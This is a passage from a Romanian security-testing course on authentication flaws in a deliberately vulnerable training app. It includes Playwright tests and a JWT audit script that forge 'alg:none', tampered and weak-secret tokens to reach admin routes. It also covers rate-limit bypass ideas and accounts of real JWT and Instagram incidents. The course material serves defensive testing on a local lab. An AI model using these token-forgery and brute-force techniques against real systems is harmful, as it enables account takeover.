Laboratorul FinPulse nu implementează MFA sau login federat, dar aproape orice aplicație reală pe care o vei testa le are. Nu ai nevoie să fii expert în protocoale; ai nevoie de lista de întrebări care găsesc defectele frecvente și de disciplina de a verifica fiecare canal de intrare, nu doar formularul principal.
:::

### 7.1 Factorii și unde se rup

![Fig. 14 — Factorii de autentificare și punctele de testare pentru MFA și login federat](/images/sessions/security-testing-owasp/sec_s3/fig14_mfa_oauth.png)
<span class="image-caption">**Fig. 14** — Factorii de autentificare și punctele de testare pentru MFA și login federat:</span>

- **Ceva ce știi** (parola, PIN-ul), **ceva ce ai** (telefonul cu aplicația TOTP, o cheie hardware FIDO2), **ceva ce ești** (amprenta, fața, deblocând de obicei o cheie locală).
- **SMS și email** ca al doilea factor sunt mai slabe (SIM swapping, phishing în timp real); TOTP este mai bun; **FIDO2/WebAuthn** (chei hardware, passkeys) este rezistent la phishing, pentru că semnătura este legată de domeniu.
- **Punctele de testare MFA:** pasul doi poate fi sărit (după parolă primești deja un token complet? apelezi direct o rută protejată?), codul este limitat ca număr de încercări, codul expiră și nu poate fi refolosit, codurile de recuperare sunt de unică folosință, dezactivarea MFA cere re-autentificare, „ține minte acest dispozitiv” nu este doar un cookie previzibil.
- **Punctele de testare OAuth 2.0 / OIDC:** `redirect_uri` validat exact (fără „începe cu”), parametrul `state` (anti-CSRF) prezent și verificat, PKCE pentru aplicațiile publice, `id_token` validat ca un JWT (Capitolul 6: semnătură, `iss`, `aud` = id-ul clientului, `exp`, `nonce`), legarea contului extern de contul local doar după email **verificat**.
- **Concluzia:** fiecare factor sau furnizor adăugat este o ușă nouă spre același cont; testezi cea mai slabă ușă, pentru că pe acolo intră atacatorul.

![Foto 5 — Chei hardware de autentificare FIDO](/images/sessions/security-testing-owasp/photos/sec_s3_yubikey.jpg)
<span class="image-caption">**Foto 5** — Chei hardware de autentificare (YubiKey 4 în variantele USB-A și USB-C și o cheie Feitian MultiPass FIDO). O cheie FIDO2 semnează provocarea serverului doar pentru domeniul pentru care a fost înregistrată, așa că un site de phishing nu poate obține o semnătură utilă. Sursa: Tony Webster, Wikimedia Commons, licență CC BY 2.0 (https://commons.wikimedia.org/wiki/File:U2F_Hardware_Authentication_Security_Keys_(Yubico_Yubikey_4_and_Feitian_MultiPass_FIDO)_(42286852310).jpg).</span>

### 7.2 Canalele alternative: aceeași regulă peste tot

WSTG are un test dedicat, **WSTG-ATHN-10 Testing for Weaker Authentication in Alternative Channel**: aplicația mobilă, API-ul public, un portal vechi de suport, integrarea cu un partener, un endpoint `/api/v0/login` rămas din altă versiune. Un exemplu tipic: interfața web cere MFA și limitează încercările, dar API-ul folosit de aplicația mobilă nu. Pentru fiecare canal din Matricea Suprafeței de Atac (Sesiunea 1) care autentifică utilizatori, repetă testele din capitolele 2–6. Incidentul Instagram din Bonus a fost găsit exact așa: pe fluxul de recuperare din aplicația mobilă, nu pe site.

::: warning 🕵️ Ochiul de Tester: Cinci întrebări rapide pentru orice ecran de MFA
(1) Dacă după parolă închid pagina de MFA și deschid direct `/dashboard` sau apelez `GET /api/v1/profile` cu ce am primit, intru? (2) Pot trimite același cod TOTP de două ori în aceeași fereastră de 30 de secunde? (3) Câte coduri greșite pot trimite până la blocare și se resetează contorul dacă cer un cod nou? (4) Dezactivarea MFA sau schimbarea telefonului cer parola și un cod? (5) Răspunsurile de eroare dezvăluie dacă parola a fost corectă („cod MFA greșit” apare doar după o parolă bună: oracol de parolă)? Fiecare „da” la primele trei sau „nu” la a patra este un finding.
:::

## Capitolul 8: Registrul de finding-uri, matricea de testare, automatizarea și co-pilotul AI ⚙️

::: info 🧠 Perspectivă
În Sesiunea 1 ai învățat să transformi o hartă într-o listă de verificări; în Sesiunea 2 ai transformat lista într-un audit de 5 minute. Pentru autentificare, lista este mai lungă și mai „stateful”: multe teste au nevoie de două sesiuni, de o resetare a laboratorului între pași sau de un inbox. De aceea capitolul adună totul într-un singur loc: registrul finding-urilor găsite, matricea completă, suita Playwright care le păzește și un prompt AI care te ajută să nu uiți cazuri.
:::

### 8.1 Registrul finding-urilor din Sesiunea 3

Fiecare finding are un raport în formatul cursului: două sunt complete mai sus (FP-SEC-301 și FP-SEC-302), iar trei dintre celelalte sunt subiectul misiunii din 9.16. Scorurile sunt calculate cu logica oficială a calculatorului FIRST CVSS 4.0.

| ID | Finding (mod vulnerabil, dacă nu e precizat altfel) | Vector CVSS 4.0 | Scor |
|---|---|---|---|
| FP-SEC-301 | JWT `alg:none` și HS256 cu `secret` acceptate; rol și tenant luate din token | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` | **9.3 Critical** |
| FP-SEC-302 | Token de resetare previzibil, returnat în răspuns, reutilizabil | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` | **9.3 Critical** |
| FP-SEC-305 | Login fără limitarea încercărilor (brute force nelimitat) | `AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` | **9.1 Critical** |
| FP-SEC-303 | Logout fără revocare pe server; `exp` neverificat (token valid pentru totdeauna) | `AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N` | **8.3 High** |
| FP-SEC-308 | Schimbarea parolei fără parola curentă, fără politică, fără revocarea sesiunilor | `AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` | **7.6 High** |
| FP-SEC-304 | Enumerarea utilizatorilor la login și la „am uitat parola” | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` | **6.9 Medium** |
| FP-SEC-307 | Cookie `fp_session` fără `HttpOnly`, `Secure`, `SameSite`, `Max-Age` | `AV:N/AC:L/AT:P/PR:N/UI:A/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N` | **5.9 Medium** |
| FP-SEC-306 | **Mod securizat (lab v3):** token-urile de resetare mai vechi rămâneau valide după o resetare reușită · **reparat în lab v4 (`175f143`), retest trecut** | `AV:N/AC:L/AT:P/PR:N/UI:P/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N` | **2.3 Low** |

Câteva alegeri de vector, explicate (le vei apăra în fața echipei):

- **FP-SEC-305** are `AT:P` (*attack requirements present*): succesul depinde de o condiție pe care atacatorul nu o controlează, și anume ca victima să aibă o parolă slabă sau compromisă în alte breșe. Impactul, odată reușit, este complet (`VC:H/VI:H`). Multe echipe ar coborî prioritatea; scorul rămâne cel calculat, iar prioritatea o discutați separat.
- **FP-SEC-303** are tot `AT:P`: atacatorul trebuie să fi obținut deja token-ul (HAR, log, XSS). Bug-ul nu fură token-ul, dar îl face valabil pentru totdeauna.
- **FP-SEC-307** are `UI:A` (*active*): exploatarea are nevoie de un XSS (Sesiunea 6) pe care victima să-l deschidă activ; lipsa flag-urilor amplifică impactul acelui XSS.
- **FP-SEC-306** a fost un finding real al modului „reparat”, găsit la primul retest al lui FP-SEC-302: un raport onest spune și ce a rămas, chiar dacă severitatea este mică. Scorul rămâne cel calculat la găsire (2.3 Low); starea se schimbă: găsit → raportat → reparat → retest trecut (caseta din 4.2).

### 8.2 Matricea de testare a autentificării (WSTG)

| ID | Verificare | Cum testezi | WSTG / ASVS 5.0 | Rezultat așteptat | FinPulse vuln | FinPulse secure |
|---|---|---|---|---|---|---|
| AU-01 | Mesaj și cod identice pentru cont inexistent / parolă greșită | 2 cereri `login`, comparație de corp și cod | WSTG-IDNT-04 · V6 | `401 Invalid email or password` | ✗ | ✓ |
| AU-02 | Timp de răspuns comparabil | 10–20 cereri alternate, mediană | WSTG-IDNT-04 · V6 | diferență sub zgomot | ✓* | ✓ |
| AU-03 | Limitarea încercărilor pe cont | 6 parole greșite, apoi cea corectă | WSTG-ATHN-03 · V6 | a 6-a → `429` + `Retry-After` | ✗ | ✓ |
| AU-04 | Limita nu se ocolește prin variante ale emailului | majuscule, spații, `+tag` | WSTG-ATHN-03 | același contor | ✗ | ✓ |
| AU-05 | Politica de parole (lungime, listă neagră) | `change-password` cu `Password123!` | WSTG-ATHN-07 · V6 | `400 weak_password` | ✗ | ✓ |
| AU-06 | Schimbarea parolei cere parola curentă | cerere fără / cu parolă curentă greșită | WSTG-ATHN-09 · V6 | `400` | ✗ | ✓ |
| AU-07 | Schimbarea parolei revocă celelalte sesiuni | 2 sesiuni, schimbare din una, verificare pe cealaltă | WSTG-SESS-06 · V7 | `401 Token revoked` | ✗ | ✓ |
| AU-08 | `forgot` nu enumeră și nu returnează token-ul | cont existent vs. inexistent | WSTG-ATHN-09, WSTG-IDNT-04 | `200` generic, identic | ✗ | ✓ |
| AU-09 | Token de resetare aleator, de unică folosință, cu expirare | inbox de test, 2 folosiri, token inventat | WSTG-ATHN-09 · V6 | 64 hex, a doua folosire → `400` | ✗ | ✓ |
| AU-10 | Token-urile vechi de resetare sunt invalidate | 2 cereri `forgot`, folosești al doilea, apoi primul; un `forgot` urmat de `change-password` | WSTG-ATHN-09 | primul → `400`; după schimbare → `400` | ✗ | ✓ (FP-SEC-306 reparat) |
| AU-11 | Cookie-ul de sesiune are `HttpOnly`, `Secure`, `SameSite`, `Max-Age` scurt | `Set-Cookie` la login | WSTG-SESS-02 · V7 | toate prezente | ✗ | ✓ |
| AU-12 | Identificator nou la fiecare login | 2 login-uri, compari `jti` / id-ul sesiunii | WSTG-SESS-03 · V7 | diferite | ✓ | ✓ |
| AU-13 | Logout revocă pe server (header și cookie) | token capturat înainte, retrimis după | WSTG-SESS-06 · V7 | `401 Token revoked` | ✗ | ✓ |
| AU-14 | Token-ul expiră (`exp` verificat, durata scurtă) | `exp` comparat cu ceasul, token expirat | WSTG-SESS-07 · V9 | `≈ 900 s`; expirat → `401` | ✗ | ✓ |
| AU-15 | JWT: `alg:none`, semnătură modificată, secret slab, altă audiență | `jwt_audit.sh` | WSTG-SESS-10 · V9 | toate → `401` | ✗ (1 din 6 ✓) | ✓ |
| AU-16 | Rolul și tenantul vin din baza de date; utilizator inexistent respins | token cu `sub: 9999` | WSTG-SESS-10 · V8/V9 | `401` | ✗ | ✓ |

✓ = comportament corect · ✗ = finding · ✓* = în modul vulnerabil timpul nu trădează contul doar pentru că MD5 este foarte rapid (vezi 2.1), nu datorită unui design corect.

![Fig. 15 — Harta de acoperire a Sesiunii 3: matricea AU-01…AU-16 pe cele două moduri ale FinPulse](/images/sessions/security-testing-owasp/sec_s3/fig15_s3_coverage.png)
<span class="image-caption">**Fig. 15** — Harta de acoperire a Sesiunii 3: matricea AU-01…AU-16 pe cele două moduri ale FinPulse:</span>

- Fiecare rând este o verificare din matrice, fiecare coloană un mod al laboratorului; roșu = finding, verde = comportament corect.
- Modul vulnerabil pică aproape toată matricea; rândul AU-12 (rotirea `jti`) și controlul semnăturii din AU-15 trec chiar și acolo.
- Modul securizat trece tot. Celula AU-10 a fost roșie la prima rulare (FP-SEC-306, Low) și a devenit verde după remedierea din lab v4: harta arată starea **după** retest, iar istoria finding-ului stă în registru și în raport (misiunea din 9.16).
- **Concluzia:** o hartă de acoperire pe două coloane („înainte” / „după”) este cel mai convingător rezumat pentru un sign-off: arată ce s-a reparat și ce a rămas, într-o singură imagine.

### 8.3 Suita Playwright a sesiunii

Fișierul `security-tests/tests/s3/authentication.spec.ts` din laborator are 12 teste pentru matricea de mai sus; fiecare test care descrie comportamentul securizat este marcat cu `knownVulnerability(labMode, …)`, deci eșuează „așteptat” în proiectul `vulnerable` și trece în `secure`. Două dintre ele, exact cum sunt în suită:

```typescript
test('logout revokes the token server-side', async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'A07 no server-side logout');
  const token = await lab.login(USERS.alice);
  expect((await request.post('/api/v1/auth/logout', { headers: bearer(token) })).status()).toBe(200);
  const after = await request.get('/api/v1/profile', { headers: bearer(token) });
  expect(after.status()).toBe(401);
  expect(await after.json()).toEqual({ error: 'unauthorized', message: 'Token revoked' });
});
```

```typescript
test('JWT with alg "none" is rejected', async ({ request, labMode }) => {
  knownVulnerability(labMode, 'A07 JWT alg=none accepted');
  const t = forgeJwt({ sub: '1003', tid: 't-alpha', role: 'admin', iss: 'finpulse', aud: 'finpulse-api', exp: nowSeconds() + 600 }, 'none');
  const r = await request.get('/api/v1/admin/users', { headers: bearer(t) });
  expect(r.status()).toBe(401);
});
```

Suportul de curs adaugă fișierul `security-tests/tests/s3/session-hardening.spec.ts`, cu verificările din capitolele 2, 5 și 6 care lipseau din suită (rotirea `jti`, durata de 900 de secunde, utilizatorul fantomă, ocolirea limitei prin majuscule, ștergerea cookie-ului la logout, testul misiunii pentru AU-10 și două teste de retest pentru FP-SEC-306). Un test interesant este cel care trece în **ambele** moduri, pentru că modul vulnerabil chiar verifică semnătura HS256:

```typescript
test('a tampered payload with the original signature is rejected', async ({ lab, request }) => {
  // passes in BOTH modes: the vulnerable build checks HS256 signatures – the bugs are alg "none" and the weak secret
  const token = await lab.login(USERS.vera);
  const [h, , s] = token.split('.');
  const forged = { ...claims(token), role: 'admin' };
  const tampered = `${h}.${Buffer.from(JSON.stringify(forged)).toString('base64url')}.${s}`;
  const r = await request.get('/api/v1/admin/users', { headers: bearer(tampered) });
  expect(r.status()).toBe(401);
});
```

Testul misiunii pentru AU-10, exact cum este în fișier (token-urile vin din `debugToken` în modul vulnerabil și din inboxul laboratorului în cel securizat, ca proiectul `vulnerable` să eșueze pe finding-ul real, nu pe un inbox gol):

```typescript
test('mission: an older reset link stops working once the password was reset', async ({ request, labMode }) => {
  knownVulnerability(labMode, 'FP-SEC-306 outstanding reset tokens stay valid after a successful reset');
  const [older, newer] = await resetTokens(request, 2);
  expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-01' } })).status()).toBe(200);
  const again = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-02' } });
  expect(again.status()).toBe(400);
  expect(await again.json()).toEqual({ error: 'invalid_token', message: 'Reset token is invalid or expired' });
});
```

Rularea:

```bash
cd security-tests
npx playwright test tests/s3 --project=secure        # 21/21 verzi, inclusiv cele trei teste FP-SEC-306
npx playwright test tests/s3 --project=vulnerable    # 17 eșecuri așteptate (finding-urile) + 4 teste trecute
```

Rezultatele reale din CI, pe commit-ul `175f143`: proiectul `secure` are 21/21 teste S3 trecute (security-gates, run 48085329083; 239/239 pentru toată suita), iar proiectul `vulnerable` are 17 eșecuri așteptate și 4 teste trecute (vulnerable-demo, run 48085329363; 0 rezultate neașteptate). Cele 4 teste care trec și în vulnerabil sunt cele care verifică un comportament corect chiar și acolo: rotirea `jti`, durata de 900 de secunde, semnătura HS256 a payload-ului modificat și ștergerea cookie-ului la logout. Rulările CI citate în această sesiune:

```text
# transcripts – ieșirile tuturor blocurilor de laborator (lab v4, commit 175f143)
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329303
# security-gates – Playwright vs SECURE 239/239, ZAP 0 FAIL / 0 WARN
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329083
# vulnerable-demo – Playwright vs VULNERABLE: 180 eșecuri așteptate, 0 neașteptate
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48085329363
# transcripts v3 (înlocuit) – dovada inițială FP-SEC-306 (RT1 -> HTTP 200)
https://github.com/gdatcu/qualiadept-security-testing-owasp/actions/runs/48079511564
```

> 💡 Știai că? Testele de autentificare **nu** au voie să ruleze în paralel pe aceeași instanță a laboratorului: un test de rate limiting care trimite 5 parole greșite pentru Vera ar bloca login-ul Verei din testul vecin. De aceea `playwright.config.ts` are `workers: 1` și fiecare test începe cu `lab.reset()`. Pe un staging real, folosește conturi dedicate pentru testele de limitare și nu le amesteca cu conturile testelor funcționale.

::: info 🧪 Laborator FinPulse: auditul JWT automat, vulnerabil vs. securizat
`examples/s3/tools/jwt_audit.sh` primește un token legitim și o rută protejată, construiește șase token-uri falsificate (`alg:none`, `alg:NONE`, payload modificat, HS256 cu `secret`, token expirat, altă audiență) și se termină cu codul de ieșire `1` dacă oricare este acceptat, ca să poată opri un job de CI.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ bash tools/jwt_audit.sh "http://localhost:3000" "$VERA" \
  /api/v1/admin/users; echo "exit code: $?"
check (/api/v1/admin/users)          status
alg none + role admin                200  ACCEPTED → finding
alg NONE (upper case)                200  ACCEPTED → finding
payload changed, original sig        401  OK
HS256 signed with 'secret'           200  ACCEPTED → finding
expired 1h ago, signed 'secret'      200  ACCEPTED → finding
other audience, signed 'secret'      200  ACCEPTED → finding
exit code: 1
```

Același audit pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026')

qa@finpulse-lab:~$ bash tools/jwt_audit.sh "http://localhost:3001" "$VERA" \
  /api/v1/admin/users; echo "exit code: $?"
check (/api/v1/admin/users)          status
alg none + role admin                401  OK
alg NONE (upper case)                401  OK
payload changed, original sig        401  OK
HS256 signed with 'secret'           401  OK
expired 1h ago, signed 'secret'      401  OK
other audience, signed 'secret'      401  OK
exit code: 0
```

- **Vulnerabil:** cinci din șase token-uri sunt acceptate (`200`, `ACCEPTED → finding`); doar „payload modificat, semnătura originală” primește `401`. Codul de ieșire este `1`.
- **Securizat:** toate primesc `401`, codul de ieșire este `0`.
- **Atenție la interpretare:** pe modul vulnerabil, ruta `/api/v1/admin/users` este accesibilă **oricărui** rol (BFLA, Sesiunea 4), deci și token-ul expirat al Verei (cu rolul `viewer`) primește `200`. Auditul JWT răspunde la întrebarea „acceptă serverul token-ul?”, nu „are utilizatorul dreptul?”: pentru a doua, ai nevoie de testele din Sesiunea 4.
:::

### 8.4 Co-pilotul AI pentru cazurile de test de autentificare

::: info 🤖 Co-pilot AI – prompt + guardrails
AI-ul este bun la **enumerarea cazurilor**: îi descrii fluxul și îți propune variații la care nu te-ai gândit (canale alternative, evenimente care ar trebui să revoce sesiuni, variante de ocolire a limitelor). Este periculos când îi dai token-uri reale, când îi accepți opțiunile de bibliotecă fără să le verifici în documentație sau când îi lași lui decizia de severitate.

**Prompt-șablon:**

```text
Ești un inginer QA specializat în securitatea autentificării (OWASP A07, ASVS 5.0 V6/V7/V9, WSTG-ATHN/SESS).
Aplicația de TEST are aceste rute (fără date reale, fără token-uri):
- POST /api/v1/auth/login {email,password} → JWT HS256 (15 min) + cookie fp_session
- POST /api/v1/auth/logout · POST /api/v1/auth/change-password {currentPassword,newPassword}
- POST /api/v1/auth/forgot {email} · POST /api/v1/auth/reset {token,newPassword}
Claims JWT: sub, tid, role, ver, jti, iat, exp, iss, aud.
Sarcina:
1. Fă un tabel de cazuri de test NEGATIVE: id, pași, rezultat așteptat (cod + mesaj), WSTG, ASVS.
2. Include evenimentele care trebuie să revoce sesiuni și variantele de ocolire a rate limiting-ului.
3. Pentru fiecare caz, spune dacă are nevoie de 2 sesiuni, de inbox de test sau de reset între pași.
4. Nu inventa opțiuni de biblioteci; marchează cu [DE VERIFICAT ÎN DOCUMENTAȚIE] orice nume de opțiune.
5. Nu atribui severități; le calculez eu în calculatorul FIRST CVSS 4.0.
```

**Guardrails – ce NU crezi pe cuvânt:**

- **Token-uri și secrete reale:** nu lipi niciodată un JWT, un cookie, un fișier HAR sau un secret de semnare într-un asistent AI. Folosește token-uri din laborator sau înlocuiește valorile cu `<JWT>`.
- **Opțiuni de bibliotecă inventate:** AI-ul poate propune opțiuni care nu există sau au alt nume (de exemplu pentru `jsonwebtoken`, `jose`, `PyJWT`). Verifică fiecare nume în documentația oficială a versiunii folosite.
- **„JWT-ul este criptat”:** un JWS semnat **nu** este criptat; doar JWE criptează. Dacă AI-ul spune altceva, corectează și mergi mai departe cu sursa (RFC 7515, RFC 7519, RFC 8725).
- **Rețete de atac pe servicii reale:** cererile de tipul „cum ocolesc rate limiting-ul site-ului X” nu au ce căuta în procesul tău; în curs testezi doar laboratorul.
- **Severitatea și prioritatea** rămân decizia ta și a echipei, calculate și argumentate.
:::

### 8.5 Fișă de recapitulare

| Subiect | De reținut | Verificare rapidă |
|---|---|---|
| AuthN vs. sesiune vs. AuthZ | Dovada, memoria dovezii, decizia pe fiecare cerere; un defect anulează verigile de după | Fig. 1 |
| Enumerare | Mesaj, cod, timp, lungime, `forgot`, înregistrare, API-uri de căutare | perechi de cereri; mediana timpilor |
| Rate limiting | `429` + `Retry-After`; cheia (cont, IP, cont + IP) contează; a 6-a încercare blocată chiar cu parola corectă | 6 parole greșite + cea corectă |
| Parole | Lungime și listă neagră, fără reguli de compoziție și expirare forțată | `Password123!` respinsă |
| Schimbarea parolei | Parola curentă + politică + revocarea tuturor sesiunilor + notificare | 2 sesiuni |
| Resetare | Răspuns generic, token aleator stocat ca hash, unică folosință, 15 min, doar pe email, token-urile vechi invalidate | inbox de test |
| Cookie | `HttpOnly`, `Secure`, `SameSite=Lax/Strict`, `Max-Age` scurt, fără `Domain` larg | `Set-Cookie` la login |
| Logout | Revocare pe server, nu doar ștergerea cookie-ului | token capturat → `401` |
| JWT | Algoritm fixat, semnătură cu secret puternic, `exp`/`iss`/`aud`, revocare (`jti`, `ver`), rolul din DB | `jwt_audit.sh` |
| MFA / OAuth | Pasul 2 nu se sare, coduri limitate și de unică folosință; `redirect_uri` exact, `state`, PKCE, `id_token` validat | 5 întrebări din 7.2 |
| OWASP | A07:2021 Identification and Authentication Failures = A07:2025 Authentication Failures | clasificare în rapoarte |

## Laboratoare Interactive FinPulse (în Browser) 🛡️

::: tip ⚡ Practică Instant (fără Docker necesar)
Testează atributele cookie de sesiune, rate limiting-ul la autentificare (`429`) și verificarea semnăturii JWT direct în browser folosind comutatorul **Vulnerabil (`:3000`) ↔ Securizat (`:3001`)** — sau comută pe **🐳 Localhost** pentru instanța locală FinPulse.
:::

<SecurityLab id="sec-lab-s3-cookies" />

<SecurityLab id="sec-lab-s3-ratelimit" />

<SecurityLab id="sec-lab-s3-jwt" />

## Capitolul 9: Provocări interactive și misiunea practică 🎮

::: info 🧠 Perspectivă
Provocările de mai jos sunt cele de pe pagina Sesiunii 3 din LMS-ul QualiAdept (componenta interactivă de provocări): alegi răspunsul, apeși **Verifică** și primești imediat explicația. Progresul tău este salvat după **ID-ul** provocării. Încearcă fiecare provocare înainte de a citi soluția din Anexă: majoritatea au un distractor plauzibil, construit după greșelile pe care le fac cel mai des testerii la început.
:::

> 💡 Știai că? Provocările sunt așezate progresiv: 9.1–9.4 sunt de nivel Ușor, 9.5–9.11 Mediu, 9.12–9.15 Avansat. Citește explicația până la capăt, nu te opri la culoarea verde: insigna „Rezolvat” arată că ai bifat provocarea, nu că ai înțeles-o.

### 9.1 Ce atac e și ce limită îl oprește?

<InteractiveChallenge id="sec-s3-8" />

### 9.2 Codul HTTP standard pentru Rate Limiting (Anti Brute-Force)

<InteractiveChallenge id="sec-s3-3" />

### 9.3 Verificarea Flag-urilor pe Cookie-ul de Sesiune

<InteractiveChallenge id="sec-s3-2" />

### 9.4 Ce algoritm declară acest header JWT?

<InteractiveChallenge id="sec-s3-9" />

### 9.5 Care observații sunt defecte de autentificare?

<InteractiveChallenge id="sec-s3-5" />

### 9.6 Ce parole noi respinge politica FinPulse secure?

<InteractiveChallenge id="sec-s3-10" />

### 9.7 Ce claim JWT revocă toate sesiunile la schimbarea parolei?

<InteractiveChallenge id="sec-s3-13" />

### 9.8 Unde e cheia contului în acest schimb HTTP?

<InteractiveChallenge id="sec-s3-11" />

### 9.9 Testarea Revocării Reale a Sesiunii pe Server

<InteractiveChallenge id="sec-s3-1" />

### 9.10 Code review: handler-ul de logout

<InteractiveChallenge id="sec-s3-6" />

### 9.11 De ce trebuia respins acest JWT?

<InteractiveChallenge id="sec-s3-4" />

### 9.12 Confuzia RS256 → HS256: ce pas o oprește?

<InteractiveChallenge id="sec-s3-12" />

### 9.13 Testul de manipulare JWT, în ordine

<InteractiveChallenge id="sec-s3-7" />

### 9.14 Token scurt + refresh rotit: ce e defect după logout?

<InteractiveChallenge id="sec-s3-15" />

### 9.15 Callback-ul OAuth care acceptă orice redirect

<InteractiveChallenge id="sec-s3-14" />

### 9.16 Misiunea practică: „Auditul autentificării” pentru release candidate-ul FinPulse

Echipa FinPulse pregătește lansarea versiunii securizate și îți cere sign-off-ul pentru zona de autentificare. Lucrezi **doar** pe laboratorul local, în ambele moduri.

1. Rulează matricea AU-01…AU-16 pe `http://localhost:3000` și `http://localhost:3001` și completează coloanele de rezultat cu dovezile tale (cererea exactă, statusul și corpul relevant, token-urile scurtate).
2. Scrie rapoartele complete (în formatul QualiAdept) pentru **trei** finding-uri din registrul 8.1 care nu au raport complet în suport: FP-SEC-303, FP-SEC-304 și FP-SEC-306. Raportul FP-SEC-306 acoperă tot ciclul de viață: dovada inițială (`RT1 → 200`, run 48079511564), remedierea (commit `175f143`) și secțiunea **Retest** cu dovada nouă (`RT1 → 400`, run 48085329303) și starea „remediat (verificat)”. Calculează scorurile în calculatorul FIRST și explică fiecare valoare a vectorului care nu este evidentă.
3. Scrie un test Playwright în `security-tests/tests/s3/` pentru AU-10 (token-urile vechi de resetare invalidate), marcat cu `knownVulnerability(labMode, 'FP-SEC-306 …')`: verde în proiectul `secure`, eșec așteptat în `vulnerable`. Adaugă cel puțin un test de retest pentru o variantă pe care remedierea trebuia s-o acopere (un link nou emis fără resetare sau schimbarea parolei).
4. Fă review remedierii din commit-ul `175f143` (`invalidateResetTokens` în `lab/src/routes/auth.js`): în trei rânduri, spune unde este apelată, ce structură de date modifică și ce test din `session-hardening.spec.ts` dovedește fiecare apel. Notează ce ar fi rămas neacoperit dacă token-urile ar fi fost invalidate doar la `reset`.
5. **Bonus:** extinde `jwt_audit.sh` cu încă două verificări la alegere (de exemplu un token fără `exp`, un token cu `iss` greșit, un token cu `kid` neașteptat în header) și rulează-l pe ambele moduri.

**Criterii de acceptanță ale misiunii:**

- fiecare rând al matricei are dovezi din ambele moduri, iar diferențele sunt explicate (de ce AU-02 „trece” în vulnerabil, de ce AU-12 trece în ambele moduri, ce s-a schimbat la AU-10 între prima rulare și retest);
- rapoartele au clasificarea OWASP 2021 **și** 2025, CWE, WSTG, ASVS, vector CVSS 4.0 complet și o recomandare de remediere concretă; raportul FP-SEC-306 are secțiunea Retest completată cu dovezi;
- testul pentru AU-10 trece în proiectul `secure`, este raportat ca „expected to fail” în proiectul `vulnerable`, cu `FP-SEC-306` în mesaj, și nu este marcat `skip` în niciun proiect;
- niciun token real și nicio cerere în afara laboratorului local; token-urile din rapoarte sunt scurtate (`eyJhbGciOi…`).

## Capitolul Bonus: Trei incidente reale de autentificare 📰

::: info 🧠 Perspectivă
Cele trei incidente de mai jos acoperă, pe rând, cele trei mari teme ale sesiunii: **verificarea token-urilor** (biblioteci JWT care credeau header-ul), **limitarea încercărilor** (un cod de 6 cifre și o limită doar per IP) și **enumerarea** (un API care spunea cui aparține un email). Niciunul nu a avut nevoie de o parolă furată.
:::

### B.1 Bibliotecile JWT (2015): „alg: none” și confuzia de algoritm

Pe 31 martie 2015, cercetătorul **Tim McLean** a publicat pe blogul Auth0 articolul *Critical vulnerabilities in JSON Web Token libraries*. Analizând mai multe biblioteci JWT populare din ecosisteme diferite (Node.js, PHP, Python, Ruby, Java și altele), a arătat două tipare grave. Primul: unele biblioteci tratau un token cu `"alg":"none"` ca fiind **valid**, deși nu avea semnătură, deci oricine își putea scrie singur payload-ul. Al doilea, mai subtil: bibliotecile care lăsau header-ul să aleagă algoritmul puteau fi păcălite să verifice un token **HS256** folosind **cheia publică RSA** a serverului pe post de secret HMAC. Cheia publică este, prin definiție, publică, deci atacatorul putea semna orice. Bibliotecile afectate au fost reparate (de exemplu, pentru `jsonwebtoken` din Node.js problema este înregistrată ca CVE-2015-9235), iar recomandarea centrală, ca serverul să fixeze algoritmul așteptat, a ajuns ulterior în **RFC 8725 – JSON Web Token Best Current Practices** (2020).

**Lecția pentru QA:** testele negative din 6.4 și `jwt_audit.sh` nu sunt „teste de pentest”, ci **teste de regresie** pentru o dependență: rulează-le la fiecare actualizare a bibliotecii JWT sau a configurației ei, pentru că exact acolo reapar problemele. Și verifică întotdeauna cele două tipare istorice: `none` în toate variantele de scriere și un HS256 semnat cu cheia publică, acolo unde serverul folosește RS256.

### B.2 Instagram (2019): un cod de 6 cifre, o limită per IP și mii de IP-uri

În iulie 2019, cercetătorul **Laxman Muthiyah** a descris cum fluxul de recuperare a parolei din aplicația mobilă Instagram, bazat pe un cod de **6 cifre** trimis pe telefon și valabil **10 minute**, putea fi forțat. Instagram limita numărul de încercări, dar limita era aplicată **per adresă IP**, iar trimiterea **concurentă** a cererilor permitea mai multe încercări înainte ca limita să intre în acțiune. Conform estimărilor lui, distribuind încercările pe câteva mii de IP-uri (ușor de închiriat de la un furnizor cloud, pentru un cost estimat de ordinul a 150 de dolari), un atacator ar fi putut parcurge cele un milion de coduri în fereastra de 10 minute și ar fi putut prelua contul. Facebook a reparat problema și i-a acordat o recompensă de **30.000 de dolari** prin programul de bug bounty.

**Lecția pentru QA:** limita pe IP nu protejează un secret cu spațiu mic de căutare. Pentru orice cod scurt (reset, OTP, MFA), testul de acceptanță este „după N încercări greșite (3–5), **codul** este invalidat”, indiferent de câte IP-uri vin cererile. Și testează **cererile paralele** (Sesiunea 7): o limită verificată și incrementată în doi pași separați poate fi depășită de cereri sosite în aceeași milisecundă.

### B.3 Twitter (2021–2022): enumerarea conturilor după email și telefon

